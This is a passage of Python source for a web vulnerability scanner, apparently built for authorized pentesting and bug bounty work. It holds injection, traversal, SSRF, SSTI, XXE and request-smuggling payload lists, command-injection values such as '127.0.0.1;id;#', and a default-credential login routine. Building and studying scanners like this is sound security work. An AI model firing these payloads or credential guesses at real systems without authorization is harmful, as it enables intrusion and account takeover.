#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
==========================================================================
 WebSentry v2.0 - All-in-One Web Pentesting / Bug Bounty Detector (60+)
==========================================================================
 Educational & Authorized-Use-ONLY vulnerability scanner covering the
 vulnerability classes that actually get paid in today's bug bounty era:

   Injection (SQL/NoSQL/LDAP/XPath/Cmd/SSTI/XXE)  |  XSS (reflected/DOM/HTML)
   SSRF / LFI / RFI / Path Traversal              |  Open Redirect / CRLF
   Request Smuggling / Cache Poisoning            |  Host Header attacks
   CORS / Clickjacking / CSRF / CSP               |  JWT / OAuth / Auth Bypass
   IDOR / Rate Limit / Enumeration                |  GraphQL / API Docs
   Smuggling / Prototype Pollution / Deserialization | postMessage / secrets
   Sensitive files / Admin panels / Listing       |  Subdomain takeover / S3
   CMS fingerprints / XML-RPC / HTTP methods      |  Source maps / WebSockets
   Verbose errors / Internal IP / Info disclosure |  WAF / Tech stack / TLS

 ONLY scan targets you own or have WRITTEN permission to test.
 Unauthorized scanning is ILLEGAL (CFAA, IT Act 2000 Sec 43/66, CMA 1990,
 EU NIS2, etc.). The --authorized flag is mandatory.

 Usage:
   python3 vuln_detector.py <url> --authorized
   python3 vuln_detector.py <url> --authorized --fast
   python3 vuln_detector.py <url> --authorized --modules sqli,xss,ssrf
   python3 vuln_detector.py <url> --authorized --list-modules
==========================================================================
"""

import sys
import os
import re
import json
import time
import ssl
import socket
import base64
import hmac
import hashlib
import argparse
import random
import threading
import urllib.parse
from datetime import datetime
from concurrent.futures import ThreadPoolExecutor, as_completed

try:
    import requests
    requests.packages.urllib3.disable_warnings()
except ImportError:
    print("[!] 'requests' library missing. Install: pip install requests")
    sys.exit(1)

# =========================================================================
# Config
# =========================================================================
USER_AGENT = "WebSentry-EduScanner/2.0"
TIMEOUT = 8
DELAY = 0.15
MAX_PAYLOADS_PER_PARAM = 8
CANARY = "ws" + "".join(random.choice("0123456789abcdef") for _ in range(6))

BANNER = r"""
  __      _        ____             ___  ___  ____
 / /____(_)___    / ___|  ___ _ __ / _ \/ _ \/ ___|
/ /-_/ _| / __|   \___ \ / _ \ '_ \| | | | | \___ \
| /\__ \ | \__ \    ___) |  __/ | | | |_| | |___) |
\_\ |/_/_| |___/   |____/ \___|_| |_|\___/|_|____/
   All-in-One Pentesting & Bug Bounty Detector v2.0
========================================================================
"""

# ---------------------------------------------------------------- headers
SECURITY_HEADERS = {
    "Content-Security-Policy":     ("high",   "CSP missing - XSS/supply risk higher"),
    "X-Frame-Options":             ("medium", "Framing possible - clickjacking risk"),
    "X-Content-Type-Options":      ("low",    "MIME-sniffing possible"),
    "Strict-Transport-Security":   ("medium", "HSTS missing - downgrade/MITM risk"),
    "Referrer-Policy":             ("low",    "Referrer leakage possible"),
    "Permissions-Policy":          ("low",    "Browser feature policy not set"),
    "Cross-Origin-Opener-Policy":  ("low",    "COOP missing (XS-Leaks)"),
    "Cross-Origin-Resource-Policy":("low",    "CORP missing (resource XS-Leaks)"),
}

# ---------------------------------------------------------------- sqli
SQLI_ERROR_SIGNATURES = [
    ("mysql",      r"you have an error in your sql syntax|warning: mysql_|mysqli?_[a-z_]+\(|unclosed quotation mark|quoted string not properly terminated"),
    ("mssql",      r"microsoft oledb|odbc sql server driver|unclosed quotation mark|incorrect syntax near|sqlsrv_[a-z_]+\("),
    ("postgresql", r"postgresql.*error|warning: pg_|pg_query\(|unterminated quoted string"),
    ("oracle",     r"ora-\d{5}|oracle error|quoted string not properly terminated"),
    ("sqlite",     r"sqlite3?\.\w+|warning: sqlite_|unrecognized token|sqlite_master"),
    ("mongodb",    r"mongoerror|bson error|cast to oid failed|e11000 duplicate key"),
    ("generic",    r"sql syntax|syntax error.*sql|sql exception|jdbc.*error|odbc.*error|sqlstate\["),
]

SQLI_PROBE_ENDPOINTS = [
    "/product", "/product.php", "/item", "/item.php", "/news", "/news.php",
    "/article.php", "/page.php", "/detail", "/view.php", "/category.php",
    "/user.php", "/product2",
]
SQLI_PARAM_NAMES = ["id", "user", "uid", "cat", "category", "item", "page",
                    "sort", "order", "filter", "q", "search", "name", "email"]

# ------------------------------------------------------------- noSQL/LDAP
NOSQL_PAYLOADS = {
    "user[$ne]": "invalid", "pass[$ne]": "invalid",
    "user[$gt]": "", "pass[$gt]": "",
    "user[$regex]": ".*", "pass[$regex]": ".*",
}
NOSQL_ERROR_SIG = r"mongoerror|cast to oid failed|bson error|SyntaxError.*query|cannot use.*query"
NOSQL_SUCCESS_SIG = r"authenticated|logged in|welcome.*admin|dashboard|login success"

LDAP_PROBES = ["*()|&'", "admin)(&))", "*)(uid=*))(|uid=*", "*)(&", "^(.*)$"]
LDAP_ERROR_SIG = r"ldap[_a-z]*\(|bad search filter|ldap_search|invalid dn syntax|ldapsearch"

XPATH_PROBES = ["' or '1'='1", "'] | //user/* |'", "1' or '1'='1", "']]|//user[position()=1]/*|'"]
XPATH_ERROR_SIG = r"xpathexception|xpath[a-z]* error|not a legal nodeset|invalid predicate|xmlsyntaxerror"

# ---------------------------------------------------------------- command
CMDI_PARAM_NAMES = ["host", "ip", "cmd", "exec", "command", "target", "ping",
                    "domain", "address", "server", "file", "path", "hostname"]
CMDI_ERROR_SIGS = [
    (r"\buid=\d+\([^)]*\)", "uid=... output echoed (id command executed)"),
    (r"/bin/(ba)?sh[: ]|sh: 1[:;]|bash: [a-z0-9_-]+[:;]", "shell error message leaked"),
    (r"\bPING\b .*\b(bytes|ttl|time=)", "PING output echoed (ping executed)"),
    (r"\broot\b\s+\b(allowed|denied)\b|command not found|No such file or directory.*bin/",
     "system command output/error leaked"),
]
CMDI_TIME_PAYLOAD = "127.0.0.1;sleep 4;#"
CMDI_ERR_PAYLOAD = "127.0.0.1;id;#"

# ------------------------------------------------------------------- ssti
SSTI_PARAM_NAMES = ["name", "tpl", "template", "msg", "view", "page",
                    "content", "text", "body", "q", "render", "preview", "id",
                    "message"]
SSTI_PAYLOADS = [
    ("{{77777777*77777777}}",  "6049382595061729", "Jinja2/Twig/Nunjucks"),
    ("${77777777*77777777}",   "6049382595061729", "Freemarker/Velocity/Thymeleaf"),
    ("#{77777777*77777777}",   "6049382595061729", "Ruby ERB/Slim"),
    ("<%= 77777777*77777777 %>", "6049382595061729", "ERB/EJS"),
    ("{{66666667*66666667}}",  "4444444488888889", "Math evaluate (confirm)"),
]

# ------------------------------------------------------------------- xxe
XXE_PAYLOAD_OOB = ('<?xml version="1.0"?><!DOCTYPE websentry ['
                   '<!ENTITY xxe "WEBS-XXE-CANARY">]>'
                   '<websentry><content>&xxe;</content></websentry>')
XXE_PAYLOAD_BLIND = '<websentry><content>&xxe;</content></websentry>'
XXE_ERROR_SIG = r"entity.*not defined|undefined entity|not well-formed|lxml|expat|xmlsyntaxerror|simplexml|domdocument"

# ------------------------------------------------------------- traversal
TRAVERSAL_PARAM_NAMES = ["path", "file", "filename", "page", "template", "doc",
                         "document", "folder", "root", "lang", "include",
                         "download", "read", "show", "source", "pdf", "img"]
TRAVERSAL_PAYLOADS = [
    "/etc/passwd", "../../../../etc/passwd", "..%2f..%2f..%2fetc%2fpasswd",
    "....//....//etc/passwd", "%2e%2e/%2e%2e/%2e%2e/etc/passwd",
    "..\\..\\..\\windows\\win.ini", "../../../../windows/win.ini",
    "php://filter/convert.base64-encode/resource=index.php",
]
LINUX_PASSWD_SIG = r"root:x:0:0|root:.*:0:0:/|daemon:x:1:1"
WIN_INI_SIG = r"\[fonts\]|\[extensions\]|\[mci extensions\]|\[mail\]"
LFI_WRAPPER_SIG = r"PD9waH[A-Za-z]|PD9waHANCg"   # base64('<?php')

# ------------------------------------------------------------------- rfi
RFI_PARAM_NAMES = ["url", "include", "path", "file", "page", "source", "site",
                   "feed", "doc", "template", "view"]
RFI_CANARY_URL = "https://websentry-canary.test/WEBSENTRY-RFI-MARKER-CANARY"

# ------------------------------------------------------------------ ssrf
SSRF_PARAM_NAMES = ["url", "uri", "src", "source", "target", "fetch", "dest",
                    "destination", "domain", "host", "site", "feed", "proxy",
                    "callback", "next", "redirect", "webhook", "report", "image", "path"]
SSRF_PAYLOADS = [
    ("http://169.254.169.254/latest/meta-data/",  r"ami-id|instance-id|iam/security-credentials|latest/meta-data", "critical", "AWS EC2 metadata reachable"),
    ("http://169.254.169.254/metadata/instance",  r"compute|subscriptionId|vmId", "critical", "Azure IMDS reachable"),
    ("http://metadata.google.internal/computeMetadata/v1/", r"computeMetadata|instance/", "critical", "GCP metadata reachable"),
    ("http://127.0.0.1:{port}/",                  r"INTERNAL-DATA|<html|<!DOCTYPE|200 OK", "high", "Internal loopback service reachable"),
    ("http://localhost:{port}/",                  r"INTERNAL-DATA|<html|<!DOCTYPE", "high", "Internal loopback service reachable"),
]

# ---------------------------------------------------------------- redirect
OPEN_REDIRECT_PARAM_NAMES = ["to", "next", "url", "redirect", "redirect_uri",
                             "return", "returnTo", "goto", "go", "dest",
                             "destination", "continue", "target", "link",
                             "out", "callback", "jump", "r", "u",
                             "redirectUrl", "returnUrl"]
OPEN_REDIRECT_EVASIONS = ["https://websentry-evil.test", "//websentry-evil.test",
                          "/\\/websentry-evil.test", "https:websentry-evil.test",
                          "https:/\\websentry-evil.test"]

# ------------------------------------------------------------------- crlf
CRLF_PAYLOADS = ["%0d%0aSet-Cookie:%20websentry=crlf-injected",
                 "%0d%0aX-Injected:%20websentry",
                 "%0aSet-Cookie:%20websentry=crlf-injected",
                 "%0d%0a%0d%0a<html>websentry"]

# ------------------------------------------------------------- smuggling
# CL.TE probe: frontend honours Content-Length (5) while the chunked body
# carries a smuggled second request -> desync on the backend
SMUGGLING_CLTE = (b"POST / HTTP/1.1\r\nHost: {host}\r\n"
                  b"Content-Type: application/x-www-form-urlencoded\r\n"
                  b"Content-Length: 5\r\nTransfer-Encoding: chunked\r\n\r\n"
                  b"0\r\n\r\nGET /websentry-smug HTTP/1.1\r\nHost: {host}\r\n\r\n")

# --------------------------------------------------------------- secrets
JS_SECRET_PATTERNS = [
    (r"AKIA[0-9A-Z]{16}",                                "critical", "AWS Access Key ID in JS"),
    (r"sk_live_[0-9a-zA-Z]{10,}",                        "critical", "Stripe live secret key"),
    (r"pk_live_[0-9a-zA-Z]{10,}",                        "medium",   "Stripe live publishable key"),
    (r"ghp_[0-9a-zA-Z]{36}|gho_[0-9a-zA-Z]{36}",         "critical", "GitHub token in JS"),
    (r"AIza[0-9A-Za-z\-_]{35}",                          "medium",   "Google API key in JS"),
    (r"xox[baprs]-[0-9a-zA-Z\-]{10,}",                   "critical", "Slack token in JS"),
    (r"-----BEGIN (RSA |EC |OPENSSH )?PRIVATE KEY-----", "critical", "Private key material in JS"),
    (r"eyJ[A-Za-z0-9_\-]{10,}\.[A-Za-z0-9_\-]{10,}\.",   "medium",   "Hardcoded JWT in JS"),
    (r"(?i)(api[_-]?key|secret|token|passwd|password)\s*[:=]\s*['\"][A-Za-z0-9_\-]{16,}['\"]", "medium", "Hardcoded credential pattern in JS"),
    (r"[0-9]{8,10}:AA[A-Za-z0-9_\-]{33}",                "critical", "Telegram bot token"),
]

# -------------------------------------------------------------------- waf
WAF_SIGNATURES = [
    (r"cloudflare|cf-ray|__cfduid|cf-chl", "Cloudflare"),
    (r"akamai|x-akamai|akamaighost", "Akamai"),
    (r"incapsula|x-iinfo|visid_incap", "Imperva Incapsula"),
    (r"sucuri|sucuri_cloudproxy", "Sucuri"),
    (r"awselb|x-amzn-requestid|aws_waf", "AWS WAF/ELB"),
    (r"fastly|x-served-by|fastly-request-id", "Fastly"),
    (r"mod_security|modsecurity", "ModSecurity"),
    (r"haproxy|x-haproxy", "HAProxy"),
    (r"envoy|xfcc", "Envoy"),
    (r"barracuda|barra_counter_session", "Barracuda"),
    (r"f5|bigipserver|ts=", "F5 BIG-IP"),
]

CMS_MARKERS = [
    (r"wp-content|wp-includes|wordpress", "WordPress", ["wp-json/wp/v2/users", "wp-login.php", "xmlrpc.php", "readme.html"]),
    (r"joomla|/media/jui/|administrator/index.php", "Joomla", ["administrator/"]),
    (r"drupal|drupal.js|sites/default/files", "Drupal", ["user/login", "update.php"]),
    (r"magento|magento/", "Magento", []),
    (r"shopify|cdn.shopify", "Shopify", []),
    (r"laravel|x-csrf-token|laravel_session", "Laravel", ["telescope", "_ignition/health-check"]),
    (r"djangorestframework|csrfmiddlewaretoken", "Django", ["admin/"]),
    (r"next\.js|__NEXT_DATA__|_next/static", "Next.js", []),
    (r"react|reactroot|reactjs", "React", []),
    (r"angular|ng-version|ng-app", "Angular", []),
    (r"vue|vuejs|v-if", "Vue.js", []),
]

API_DOC_PATHS = [
    ("swagger.json",        "high",   "OpenAPI/Swagger JSON exposed"),
    ("openapi.json",        "high",   "OpenAPI JSON exposed"),
    ("api-docs",            "medium", "API docs UI exposed"),
    ("api/docs",            "medium", "API docs UI exposed"),
    ("swagger-ui/",         "medium", "Swagger UI exposed"),
    ("swagger-ui.html",     "medium", "Swagger UI exposed"),
    ("v2/api-docs",         "medium", "Spring REST docs exposed"),
    ("v3/api-docs",         "medium", "Spring REST docs exposed"),
    ("redoc",               "low",    "ReDoc docs exposed"),
    ("graphiql",            "low",    "GraphiQL IDE exposed"),
    (".well-known/openapi", "low",    "OpenAPI discovery doc exposed"),
]

GRAPHQL_PATHS = ["/graphql", "/api/graphql", "/v1/graphql", "/graphql/console",
                 "/graphiql", "/api/graphiql", "/query", "/gql"]

GRAPHQL_INTROSPECTION = {"query": "{ __schema { types { name } } }"}

SUB_TAKEOVER_FINGERPRINTS = [
    (r"There isn'?t a GitHub Pages site here", "GitHub Pages", "high"),
    (r"NoSuchBucket|The specified bucket does not exist", "AWS S3", "high"),
    (r"404 Web Site not found|404 Web Site not found\.", "Azure", "high"),
    (r"Fastly error: unknown domain", "Fastly", "high"),
    (r"heroku.*no such app|No such app", "Heroku", "high"),
    (r"The request could not be satisfied.*CloudFront", "CloudFront", "high"),
    (r"Shopify.*store not available|Sorry, this shop is currently unavailable", "Shopify", "high"),
    (r"There is no app running at this address", "Netlify", "high"),
    (r"Whatever you were looking for doesn't exist", "Surge.sh", "high"),
    (r"domain.*not.*found.*vercel|DEPLOYMENT_NOT_FOUND", "Vercel", "high"),
]

SENSITIVE_PATHS = [
    (".env",                 "high",   "Environment file exposed - secrets/keys"),
    (".env.local",           "high",   "Local env file exposed"),
    (".env.production",      "high",   "Production env file exposed"),
    (".git/config",          "high",   "Git repository exposed - source leak"),
    (".git/HEAD",            "high",   "Git repository exposed"),
    (".svn/entries",         "high",   "SVN repository exposed"),
    (".hg/store",            "high",   "Mercurial repository exposed"),
    (".DS_Store",            "low",    "macOS .DS_Store leaked (dir names)"),
    ("backup.sql",           "high",   "Database backup exposed"),
    ("dump.sql",             "high",   "Database dump exposed"),
    ("db.sql",               "high",   "Database file exposed"),
    ("archive.zip",          "high",   "Archive/backup zip exposed"),
    ("backup.zip",           "high",   "Backup zip exposed"),
    ("site.zip",             "high",   "Site archive exposed"),
    ("www.zip",              "high",   "Web root archive exposed"),
    ("config.php.bak",       "high",   "Config backup exposed"),
    ("wp-config.php.bak",    "high",   "WordPress config backup exposed"),
    ("web.config.bak",       "high",   "IIS web.config backup exposed"),
    ("id_rsa",               "critical", "SSH private key exposed!"),
    (".htaccess",            "medium", ".htaccess exposed"),
    ("phpinfo.php",          "medium", "phpinfo() page exposed"),
    ("info.php",             "medium", "phpinfo() page exposed"),
    ("test.php",             "low",    "Test file exposed"),
    ("phpmyadmin/",          "high",   "phpMyAdmin exposed"),
    ("server-status",        "low",    "Apache server-status exposed"),
    ("composer.json",        "low",    "composer.json exposed (dependency info)"),
    ("package.json",         "low",    "package.json exposed (dependency info)"),
    (".npmrc",               "high",   ".npmrc exposed - may contain registry tokens"),
    ("actuator/env",         "critical", "Spring Boot Actuator env exposed"),
    ("actuator",             "medium", "Spring Boot Actuator exposed"),
    ("debug/vars",           "medium", "Go expvar debug endpoint exposed"),
    ("_profiler",            "medium", "Symfony profiler exposed"),
    ("telescope",            "medium", "Laravel Telescope exposed"),
    ("elmah.axd",            "high",   "ELMAH error log exposed"),
]

ADMIN_PATHS = ["admin/", "admin.php", "administrator/", "wp-admin/", "manage/",
               "manager/html", "dashboard/", "panel/", "control/", "cpanel/",
               "admin/login", "login/admin", "api/admin", "admin-internal",
               "internal-admin", "internal/"]

DIRS_LISTING = ["uploads/", "images/", "files/", "assets/", "backup/", "static/",
                "media/", "docs/", "download/", "tmp/", "storage/", "public/"]

# =========================================================================
# Console helpers
# =========================================================================
def c(text, code):
    return f"\033[{code}m{text}\033[0m"


def sev_color(sev):
    return {"critical": "1;91", "high": "91", "medium": "93",
            "low": "96", "info": "92", "ok": "92"}.get(sev, "0")


def log(sev, msg):
    print(f"      [{c(sev.upper(), sev_color(sev))}] {msg}")


def threading_lock():
    return threading.Lock()


def sev_rank(sev):
    return {"critical": 0, "high": 1, "medium": 2, "low": 3, "info": 4}.get(sev, 5)


# =========================================================================
# Finding
# =========================================================================
class Finding:
    def __init__(self, severity, title, detail, evidence="", module="", owasp=""):
        self.severity = severity
        self.title = title
        self.detail = detail
        self.evidence = evidence[:400]
        self.module = module
        self.owasp = owasp

    def as_dict(self):
        return {"severity": self.severity, "title": self.title,
                "detail": self.detail, "evidence": self.evidence,
                "module": self.module, "owasp": self.owasp}


class CombinedResponse:
    """Merged view of a GET probe and a form-POST probe of the same parameter.

    Injection modules match signatures against .text / .content and inspect
    .status_code / .headers; merging both channels lets POST-only
    vulnerabilities (form submissions) be detected by the same code paths
    used for GET parameters."""

    def __init__(self, responses):
        self.responses = list(responses)
        self.status_code = min(r.status_code for r in responses)
        primary = next(r for r in responses if r.status_code == self.status_code)
        self.headers = primary.headers
        self.url = getattr(primary, "url", "")
        self.content = b"".join(r.content for r in responses
                                if getattr(r, "content", None))
        self.text = "\n".join(r.text for r in responses
                              if getattr(r, "text", None))


# =========================================================================
# Main detector class - core + Module Group A (recon & injection family)
# =========================================================================
class VulnDetector:

    def __init__(self, base_url, args=None):
        args = args or argparse.Namespace(delay=DELAY, timeout=TIMEOUT,
                                          fast=False, threads=1)
        self.base_url = base_url.rstrip("/")
        parsed = urllib.parse.urlparse(self.base_url)
        self.scheme = parsed.scheme or "http"
        self.host = parsed.hostname or ""
        self.port = parsed.port or (443 if self.scheme == "https" else 80)
        self.delay = max(0.0, args.delay)
        self.timeout = max(1, args.timeout)
        self.fast = args.fast
        self.threads = max(1, args.threads)
        self.session = requests.Session()
        self.session.headers.update({"User-Agent": USER_AGENT})
        self.session.verify = False
        self.findings = []
        self._seen = set()
        self._lock = threading_lock()
        self._discovery_lock = threading_lock()
        self.found_creds = None
        self.requests_made = 0
        self.errors = []
        self._home = None
        self._links = None
        self._forms = None
        self._form_meta = None

    # ------------------------------------------------------------- helpers
    def add(self, sev, title, detail, evidence="", module="", owasp=""):
        key = (title, detail)
        with self._lock:
            if key in self._seen:
                return
            self._seen.add(key)
            self.findings.append(Finding(sev, title, detail, evidence, module, owasp))
        log(sev, title)

    def _pace(self):
        time.sleep(self.delay)

    def short(self, url):
        return url.replace(self.base_url, "") or "/"

    def safe_get(self, url, allow_redirects=True, headers=None, timeout=None):
        try:
            self._pace()
            with self._lock:
                self.requests_made += 1
            return self.session.get(url, timeout=timeout or self.timeout,
                                    allow_redirects=allow_redirects, headers=headers)
        except requests.RequestException as e:
            return None

    def safe_post(self, url, data=None, js=None, headers=None, allow_redirects=False,
                  timeout=None):
        try:
            self._pace()
            with self._lock:
                self.requests_made += 1
            if js is not None:
                return self.session.post(url, json=js, timeout=timeout or self.timeout,
                                         allow_redirects=allow_redirects, headers=headers)
            return self.session.post(url, data=data, timeout=timeout or self.timeout,
                                     allow_redirects=allow_redirects, headers=headers)
        except requests.RequestException:
            return None

    def _open_raw_socket(self, host, port, timeout=4.0):
        """Open a TCP socket, wrapped in TLS when targeting an https:// origin."""
        raw = socket.create_connection((host, port), timeout=timeout)
        raw.settimeout(timeout)
        if self.scheme == "https":
            ctx = ssl.create_default_context()
            ctx.check_hostname = False
            ctx.verify_mode = ssl.CERT_NONE
            return ctx.wrap_socket(raw, server_hostname=host)
        return raw

    def raw_request(self, host, port, payload_bytes, timeout=4.0):
        """Send a raw TCP/TLS payload, return all response bytes (or None)."""
        try:
            with self._open_raw_socket(host, port, timeout=timeout) as s:
                s.sendall(payload_bytes)
                buf = b""
                deadline = time.time() + timeout
                while time.time() < deadline:
                    try:
                        chunk = s.recv(4096)
                    except (socket.timeout, ssl.SSLWantReadError):
                        break
                    if not chunk:
                        break
                    buf += chunk
                return buf
        except OSError:
            return None

    def timed_get(self, url, allow_redirects=True):
        """GET and return (response, elapsed_seconds)."""
        t0 = time.time()
        r = self.safe_get(url, allow_redirects=allow_redirects)
        return r, time.time() - t0

    def probe(self, probe_url, param, payload, allow_redirects=True):
        """Probe a parameter via GET and, when the URL is a discovered POST
        form action, submit the form itself with the payload injected into
        the target field (dummy values elsewhere). Returns a combined
        response covering both channels, or None when both fail."""
        responses = []
        r = self.safe_get(self.with_param(probe_url, param, payload),
                          allow_redirects=allow_redirects)
        if r is not None:
            responses.append(r)
        meta = self.form_meta().get(probe_url)
        if meta and meta.get("fields") and meta.get("method") == "POST":
            data = {f: "websentry" for f in meta["fields"] if f != param}
            data[param] = payload
            r2 = self.safe_post(probe_url, data=data)
            if r2 is not None:
                responses.append(r2)
        if not responses:
            return None
        return responses[0] if len(responses) == 1 else CombinedResponse(responses)

    def probe_timed(self, probe_url, param, payload):
        """Time-aware probe(): measures the GET channel and the form-POST
        channel, returns (response_for_status_check, max elapsed seconds)."""
        r_ref, best_t = None, 0.0
        r, t = self.timed_get(self.with_param(probe_url, param, payload))
        if r is not None:
            r_ref, best_t = r, t
        meta = self.form_meta().get(probe_url)
        if meta and meta.get("fields") and meta.get("method") == "POST":
            data = {f: "websentry" for f in meta["fields"] if f != param}
            data[param] = payload
            t0 = time.time()
            r2 = self.safe_post(probe_url, data=data)
            if r2 is not None:
                t2 = time.time() - t0
                if t2 > best_t:
                    best_t = t2
                if r_ref is None or r2.status_code < r_ref.status_code:
                    r_ref = r2
        return r_ref, best_t

    # -------------------------------------------------- page/discovery cache
    def get_home(self):
        if self._home is not None:
            return self._home
        with self._discovery_lock:
            if self._home is None:
                self._home = self.safe_get(self.base_url)
            return self._home

    def discover_links(self):
        """Same-origin links from homepage -> set of full URLs."""
        if self._links is not None:
            return self._links
        with self._discovery_lock:
            if self._links is not None:
                return self._links
            links = set()
            base_parsed = urllib.parse.urlparse(self.base_url)
            base_origin = (base_parsed.scheme.lower(), base_parsed.netloc.lower())
            r = self._home if self._home is not None else self.safe_get(self.base_url)
            if self._home is None and r is not None:
                self._home = r
            if r is not None:
                for href in re.findall(r'<a[^>]+href=["\']?([^"\'> ]+)', r.text, re.I):
                    full = urllib.parse.urljoin(self.base_url + "/", href).split("#")[0]
                    fp = urllib.parse.urlparse(full)
                    if (fp.scheme.lower(), fp.netloc.lower()) == base_origin:
                        links.add(full)
            self._links = links
            return links

    def discover_form_targets(self):
        """[(probe_url, param_name)] from HTML forms + fallback params."""
        if self._forms is not None:
            return self._forms
        links = self.discover_links()
        with self._discovery_lock:
            if self._forms is not None:
                return self._forms
            targets = []
            seen = set()
            form_meta = {}
            pages = ["/", "/index.php", "/index.html", "/search", "/product", "/products",
                     "/login", "/register", "/ping", "/xml", "/upload", "/deserialize"]
            for link in sorted(links):
                path = urllib.parse.urlparse(link).path
                if path not in ("", "/") and path not in pages and len(pages) < 26:
                    pages.append(path)
            for page_path in pages:
                r = self.safe_get(self.base_url + page_path)
                if r is None or "<form" not in r.text.lower():
                    continue
                # parse each <form> block separately: its action, method, fields
                for chunk in re.split(r"<form\b", r.text, flags=re.I)[1:]:
                    chunk = chunk.split("</form>")[0]
                    mact = re.search(r"action=['\"]?([^'\" >]+)", chunk, re.I)
                    action = mact.group(1) if mact else ""
                    method = "POST" if re.search(r"method=['\"]?post", chunk, re.I) else "GET"
                    fields = [f for f in re.findall(
                        r"<(?:input|textarea|select)[^>]*name=['\"]?([^'\" >]+)",
                        chunk, re.I) if f.lower() not in ("submit", "button")]
                    if not fields:
                        continue
                    full = urllib.parse.urljoin(self.base_url + page_path, action)
                    meta = form_meta.setdefault(full, {"fields": [], "method": method})
                    for name in fields:
                        if name not in meta["fields"]:
                            meta["fields"].append(name)
                        key = (full, name)
                        if key not in seen:
                            seen.add(key)
                            targets.append(key)
            for p in ["q", "search", "id", "page", "cat", "msg", "name"]:
                targets.append((self.base_url + "/", p))
            # publish both caches atomically so concurrent threads never read partial state
            self._form_meta = form_meta
            self._forms = targets
            return targets

    def form_meta(self):
        """{action_url: {'fields': [...], 'method': 'POST'|'GET'}} (lazy discovery)."""
        if self._form_meta is None:
            self.discover_form_targets()
        return self._form_meta

    def param_targets(self, param_names, extra_paths=()):
        """Build (url, param) probes for a module.

        Priority order: known endpoints x top params, links that already
        carry query parameters (real injection points), discovered forms,
        then the remaining candidates."""
        targets = []
        for ep in extra_paths:
            for p in param_names[:3]:
                targets.append((self.base_url + ep, p))
        for link in list(self.discover_links())[:20]:
            parsed = urllib.parse.urlparse(link)
            if not parsed.query:
                continue
            for name, _val in urllib.parse.parse_qsl(parsed.query,
                                                     keep_blank_values=True):
                targets.append((link, name))
        for probe_url, param in self.discover_form_targets()[:12]:
            targets.append((probe_url, param))
        for ep in extra_paths:
            for p in param_names[3:8]:
                targets.append((self.base_url + ep, p))
        for link in list(self.discover_links())[:20]:
            parsed = urllib.parse.urlparse(link)
            if parsed.path in ("", "/") or parsed.query:
                continue
            for p in param_names[:6]:
                targets.append((link, p))
        for probe_url, param in self.discover_form_targets()[-7:]:
            targets.append((probe_url, param))
        uniq, seen_t = [], set()
        for t in targets:
            if t not in seen_t:
                seen_t.add(t)
                uniq.append(t)
        return uniq

    @staticmethod
    def with_param(url, param, value):
        parsed = urllib.parse.urlsplit(url)
        pairs = urllib.parse.parse_qsl(parsed.query, keep_blank_values=True)
        replaced = False
        new_pairs = []
        for k, v in pairs:
            if k == param:
                if not replaced:
                    new_pairs.append((k, value))
                    replaced = True
            else:
                new_pairs.append((k, v))
        if not replaced:
            new_pairs.append((param, value))
        query = urllib.parse.urlencode(new_pairs)
        return urllib.parse.urlunsplit((parsed.scheme, parsed.netloc,
                                        parsed.path, query, parsed.fragment))

    # =====================================================  1. security headers
    def m_security_headers(self):
        r = self.get_home()
        if r is None:
            return
        present = {k.lower() for k in r.headers}
        for hdr, (sev, why) in SECURITY_HEADERS.items():
            if hdr.lower() not in present:
                self.add(sev, f"Missing header: {hdr}", why, f"GET {self.base_url}",
                         "security_headers", "A05")

    # =====================================================  2. cookie flags
    def m_weak_credentials(self):
        """Try a small set of default credentials on discovered login forms."""
        self.found_creds = None
        pairs = [("admin", "admin"), ("admin", "admin123"),
                 ("admin", "password"), ("admin", "123456"),
                 ("admin", "password123"), ("admin", "admin@123"),
                 ("root", "root"), ("user", "user123"), ("test", "test"),
                 ("guest", "guest"), ("admin", "letmein"), ("admin", "changeme")]
        logins = []
        for url, meta in self.form_meta().items():
            fields = meta.get("fields", [])
            if meta.get("method") == "POST" and \
               any("pass" in f.lower() or "pwd" in f.lower() for f in fields):
                logins.append((url, fields))
        logins.append((self.base_url + "/login", ["username", "password"]))
        seen = set()
        for url, fields in logins[:3]:
            if url in seen:
                continue
            seen.add(url)
            pf = next((f for f in fields
                       if "pass" in f.lower() or "pwd" in f.lower()), "password")
            uf = next((f for f in fields if f != pf), "username")
            for u, p in pairs:
                resp = self.safe_post(url, data={uf: u, pf: p})
                if resp is None:
                    continue
                loc = (resp.headers.get("Location") or "").lower()
                sc = (resp.headers.get("Set-Cookie") or "").lower()
                success = ("session=" in sc
                           or (300 <= resp.status_code < 400
                               and "login" not in loc and "error" not in loc)
                           or bool(re.search(r"welcome|dashboard|logged[ -]?in|"
                                             r"my account", resp.text.lower())))
                if success:
                    self.found_creds = (url, uf, pf, u, p)
                    self.add("critical",
                             f"Weak/default credentials accepted at {self.short(url)}",
                             f"Default credentials {u}/{p} grant access - "
                             f"takeover and credential-stuffing risk",
                             f"POST {self.short(url)} {uf}={u} {pf}={p}",
                             "weak_credentials", "A07")
                    break
            if self.found_creds:
                break

    @staticmethod
    def _get_set_cookies(resp):
        raw = getattr(resp, "raw", None)
        raw_hdrs = getattr(raw, "headers", None)
        if raw_hdrs is not None and hasattr(raw_hdrs, "getlist"):
            vals = raw_hdrs.getlist("Set-Cookie")
            if vals:
                return vals
        return [v for k, v in resp.headers.items() if k.lower() == "set-cookie"]

    def m_cookie_flags(self):
        r = self.get_home()
        if r is None:
            return
        set_cookies = list(self._get_set_cookies(r))
        # active check: if weak/default credentials were accepted earlier,
        # log in and inspect the issued session cookie's flags
        creds = getattr(self, "found_creds", None)
        if creds:
            url, uf, pf, u, p = creds
            resp = self.safe_post(url, data={uf: u, pf: p})
            if resp is not None:
                for v in self._get_set_cookies(resp):
                    if "session" in v.lower():
                        set_cookies.append(v)
                        break
        for sc in set_cookies:
            name = sc.split("=")[0].strip()
            low = sc.lower()
            missing = [f for f in ("httponly", "secure", "samesite") if f not in low]
            if missing and "=" in sc:
                self.add("medium", f"Cookie '{name}' missing flags: {', '.join(missing)}",
                         f"Session cookie without {', '.join(missing)} - theft/CSRF risk",
                         sc[:120], "cookie_flags", "A05")

    # =====================================================  3. server disclosure
    def m_server_disclosure(self):
        r = self.get_home()
        if r is None:
            return
        server = r.headers.get("Server", "")
        powered = r.headers.get("X-Powered-By", "")
        if server and re.search(r"\d+\.\d+", server):
            self.add("low", "Server version disclosed",
                     "Version in Server header helps match known exploits",
                     f"Server: {server}", "server_disclosure", "A05")
        if powered:
            self.add("low", "Framework/language disclosed (X-Powered-By)",
                     "Tech stack revealed to attackers", powered,
